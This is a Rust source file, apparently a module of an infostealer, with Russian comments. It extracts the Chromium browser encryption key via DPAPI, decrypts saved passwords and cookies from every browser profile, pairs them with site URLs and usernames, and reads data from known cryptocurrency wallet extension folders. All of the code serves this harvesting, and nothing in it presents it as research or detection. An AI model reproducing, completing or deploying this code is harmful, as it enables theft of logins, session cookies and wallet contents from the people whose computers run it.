// rust | src/browser.rs | runtime: Win/macOS | цель: парсинг браузеров через байтовый поиск (без from_utf8_lossy)
use std::fs;
use std::path::Path;
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use serde_json::{json, Value};

pub const WALLET_IDS: &[&str] = &[
    "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "egjidjbpglichdcondbcbdnbeeppgdph",
    "bfnaelmomeimhlpmgjnjophhpkkoljpa",
    "fcoeoabgfenejglgabodjmbnoeaemnf",
    "fhjfmfjnmckjgelkplmffjkgjgkpggpm",
];

pub fn get_aes_key(local_state_path: &Path) -> Option<Vec<u8>> {
    let content = fs::read_to_string(local_state_path).ok()?;
    let json: Value = serde_json::from_str(&content).ok()?;
    let encrypted_key_b64 = json["os_crypt"]["encrypted_key"].as_str()?;
    let encrypted_key = B64.decode(encrypted_key_b64).ok()?;
    let dpapi_blob = &encrypted_key[5..];

    #[cfg(windows)]
    {
        crate::dpapi::unprotect(dpapi_blob)
    }
    #[cfg(not(windows))]
    {
        Some(dpapi_blob.to_vec())
    }
}

pub fn decrypt_aes_gcm(encrypted: &[u8], key: &[u8]) -> Option<String> {
    use aes_gcm::{aead::Aead, Aes256Gcm, KeyInit, Nonce};
    if encrypted.len() < 15 { return None; }
    let nonce_bytes = &encrypted[3..15];
    let ciphertext = &encrypted[15..];
    let cipher = Aes256Gcm::new_from_slice(key).ok()?;
    let nonce = Nonce::from_slice(nonce_bytes);
    let plain = cipher.decrypt(nonce, ciphertext).ok()?;
    String::from_utf8(plain).ok()
}

/// Находит все вхождения подстроки в байтах
fn find_all(data: &[u8], needle: &[u8]) -> Vec<usize> {
    let mut positions = Vec::new();
    if needle.is_empty() || needle.len() > data.len() { return positions; }
    let mut start = 0;
    while let Some(pos) = data[start..].windows(needle.len()).position(|w| w == needle) {
        positions.push(start + pos);
        start += pos + 1;
    }
    positions
}

/// Извлекает printable ASCII строку начиная с позиции (до первого непечатаемого байта)
fn extract_printable(data: &[u8], start: usize, max_len: usize) -> String {
    let end = (start + max_len).min(data.len());
    let mut result = Vec::new();
    for &b in &data[start..end] {
        if b >= 0x20 && b < 0x7F {
            result.push(b);
        } else {
            break;
        }
    }
    String::from_utf8_lossy(&result).to_string()
}

/// Парсит Login Data бинарно: ищем "v10"/"v11" и расшифровываем, URL ищем рядом
pub fn parse_logins_binary(login_data: &Path, aes_key: &[u8]) -> Vec<Value> {
    let mut out = Vec::new();
    let data = match fs::read(login_data) {
        Ok(d) => d,
        Err(_) => return out,
    };

    let v10_positions = find_all(&data, b"v10");
    let v11_positions = find_all(&data, b"v11");
    let mut encrypted_positions: Vec<usize> = Vec::new();
    encrypted_positions.extend(v10_positions);
    encrypted_positions.extend(v11_positions);
    encrypted_positions.sort();

    for &enc_pos in &encrypted_positions {
        let enc_end = (enc_pos + 256).min(data.len());
        let encrypted = &data[enc_pos..enc_end];

        if let Some(pass) = decrypt_aes_gcm(encrypted, aes_key) {
            if pass.is_empty() || pass.len() > 200 { continue; }

            let search_start = enc_pos.saturating_sub(2048);
            let search_region = &data[search_start..enc_pos];

            // Ищем URL — сначала https://, потом http://
            let mut url = String::new();
            for needle in &[b"https://".as_slice(), b"http://".as_slice()] {
                if let Some(rel_pos) = search_region.windows(needle.len()).rposition(|w| w == *needle) {
                    let abs_pos = search_start + rel_pos;
                    url = extract_printable(&data, abs_pos, 200);
                    if url.len() > 10 { break; }
                }
            }

            // Ищем username между URL и паролем
            let mut username = String::new();
            if !url.is_empty() {
                let url_end = search_start + search_region.windows(url.as_bytes().len())
                    .rposition(|w| w == url.as_bytes())
                    .map(|p| search_start + p + url.len())
                    .unwrap_or(search_start);
                let between = &data[url_end..enc_pos];
                let mut best = String::new();
                let mut current = Vec::new();
                for &b in between {
                    if b >= 0x20 && b < 0x7F {
                        current.push(b);
                    } else {
                        if current.len() >= 3 && current.len() <= 50 && current.len() > best.len() {
                            best = String::from_utf8_lossy(&current).to_string();
                        }
                        current.clear();
                    }
                }
                if current.len() >= 3 && current.len() <= 50 && current.len() > best.len() {
                    best = String::from_utf8_lossy(&current).to_string();
                }
                username = best;
            }

            if !url.is_empty() {
                out.push(json!({
                    "site": url,
                    "user": username,
                    "pass": pass
                }));
            }
        }
    }
    out
}

/// Парсит Cookies бинарно
pub fn parse_cookies_binary(cookies_db: &Path, aes_key: &[u8]) -> Vec<Value> {
    let mut out = Vec::new();
    let data = match fs::read(cookies_db) {
        Ok(d) => d,
        Err(_) => return out,
    };

    let v10_positions = find_all(&data, b"v10");
    let v11_positions = find_all(&data, b"v11");
    let mut encrypted_positions: Vec<usize> = Vec::new();
    encrypted_positions.extend(v10_positions);
    encrypted_positions.extend(v11_positions);
    encrypted_positions.sort();

    for &enc_pos in &encrypted_positions {
        let enc_end = (enc_pos + 256).min(data.len());
        let encrypted = &data[enc_pos..enc_end];

        if let Some(val) = decrypt_aes_gcm(encrypted, aes_key) {
            if val.is_empty() || val.len() > 500 { continue; }

            let search_start = enc_pos.saturating_sub(512);
            let search_region = &data[search_start..enc_pos];

            let mut host = String::new();
            for i in (0..search_region.len()).rev() {
                if search_region[i] == b'.' && i + 2 < search_region.len() {
                    let candidate = extract_printable(search_region, i, 60);
                    if candidate.contains('.') && candidate.len() >= 5 && candidate.len() <= 50 {
                        host = candidate.trim_start_matches('.').to_string();
                        break;
                    }
                }
            }

            if !host.is_empty() {
                out.push(json!({"host": host, "value": val}));
            }
        }
    }
    out
}

pub fn harvest_wallets(ext_settings: &Path, profile_tag: &str) -> Vec<Value> {
    let mut out = Vec::new();
    if !ext_settings.exists() { return out; }
    for wid in WALLET_IDS.iter() {
        let wp = ext_settings.join(wid);
        if wp.exists() {
            if let Ok(rd) = fs::read_dir(&wp) {
                for e in rd.flatten() {
                    let p = e.path();
                    if p.is_file() {
                        if let Ok(data) = fs::read(&p) {
                            out.push(json!({
                                "wallet": wid,
                                "profile": profile_tag,
                                "file": p.file_name().unwrap_or_default().to_string_lossy(),
                                "size": data.len(),
                                "hex_head": hex::encode(&data[..data.len().min(64)])
                            }));
                        }
                    }
                }
            }
        }
    }
    out
}

pub fn harvest_browser(browser_root: &Path, tag: &str) -> Option<Value> {
    let local_state = browser_root.join("Local State");
    if !local_state.exists() { return None; }
    let aes_key = get_aes_key(&local_state)?;

    let mut logins = Vec::new();
    let mut cookies = Vec::new();
    let mut wallets = Vec::new();

    if let Ok(rd) = fs::read_dir(browser_root) {
        for e in rd.flatten() {
            let prof = e.path();
            if !prof.is_dir() { continue; }
            let pname = match prof.file_name().and_then(|n| n.to_str()) {
                Some("Default") => "Default",
                Some(s) if s.starts_with("Profile") => s,
                _ => continue,
            };
            let full_tag = format!("{}:{}", tag, pname);

            let ld = prof.join("Login Data");
            if ld.exists() {
                logins.extend(parse_logins_binary(&ld, &aes_key));
            }
            let ck = prof.join("Cookies");
            if ck.exists() {
                cookies.extend(parse_cookies_binary(&ck, &aes_key));
            }
            let les = prof.join("Local Extension Settings");
            if les.exists() {
                wallets.extend(harvest_wallets(&les, &full_tag));
            }
        }
    }

    if logins.is_empty() && cookies.is_empty() && wallets.is_empty() {
        return None;
    }

    Some(json!({
        "browser": tag,
        "logins": logins,
        "cookies": cookies,
        "wallets": wallets
    }))
}